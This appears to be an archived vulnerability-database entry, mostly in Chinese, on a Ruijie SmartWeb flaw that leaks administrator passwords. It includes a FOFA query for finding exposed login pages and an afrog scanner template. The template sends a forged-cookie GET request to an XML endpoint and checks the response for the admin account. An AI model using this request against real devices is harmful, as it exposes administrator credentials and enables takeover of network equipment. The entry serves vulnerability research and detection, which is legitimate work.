---
title: 'ruijie-smartweb-password-disclosure: Ruijie smartweb password information disclosure'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: Ruijie SmartWeb
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/ruijie-smartweb-password-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/lFpeGCKMEtlFyecpDZw3odlff0f6XJoHuOmN_mT_8Pob4RkwZsi8Vye_NFFLkmj6TG008RPKKWqmuoqFSlz845hnpK05R_fj4mRmuk-VdcPqJJKcIA
references:
- https://beaglesecurity.com/blog/vulnerability/ruijie-smartweb-management-system-password-information-disclosure.html
- https://github.com/emadshanab/Goby-POC4/blob/main/Ruijie_smartweb_password_information_disclosure.json
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2021-17369.yaml
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7Smartweb%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.ddosi.org/afrog/
---

# ruijie-smartweb-password-disclosure: Ruijie smartweb password information disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lFpeGCKMEtlFyecpDZw3odlff0f6XJoHuOmN_mT_8Pob4RkwZsi8Vye_NFFLkmj6TG008RPKKWqmuoqFSlz845hnpK05R_fj4mRmuk-VdcPqJJKcIA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie SmartWeb
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

锐捷网络股份有限公司无线smartweb管理系统存在逻辑缺陷漏洞，攻击者可从漏洞获取到管理员账号密码，从而以管理员权限登录。fofa: app="Ruijie-WiFi" && title="无线smartWeb--登录页面"

## PoC

```yaml
id: ruijie-smartweb-password-disclosure

info:
  name: Ruijie smartweb password information disclosure
  author: zan8in
  severity: high
  verified: true
  description: |-
    锐捷网络股份有限公司无线smartweb管理系统存在逻辑缺陷漏洞，攻击者可从漏洞获取到管理员账号密码，从而以管理员权限登录。
    fofa: app="Ruijie-WiFi" && title="无线smartWeb--登录页面"
  tags: ruijie,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /web/xml/webuser-auth.xml
      headers:
        Cookie: "login=1; oid=1.3.6.1.4.1.4881.1.1.10.1.3; type=WS5302; auth=Z3Vlc3Q6Z3Vlc3Q%3D; user=guest"
    expression: |
      response.status == 200 && response.body.bcontains(b'<![CDATA[   admin]]>')
expression: r0()
```

独立文件：[`pocs/2025/2025_ruijie-smartweb-password-disclosure-ruijie-smartweb-password-information-disclosure.yaml`](../../pocs/2025/2025_ruijie-smartweb-password-disclosure-ruijie-smartweb-password-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/ruijie-smartweb-password-disclosure.yaml
- https://beaglesecurity.com/blog/vulnerability/ruijie-smartweb-management-system-password-information-disclosure.html
- https://github.com/emadshanab/Goby-POC4/blob/main/Ruijie_smartweb_password_information_disclosure.json
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2021-17369.yaml
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7Smartweb%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.ddosi.org/afrog/
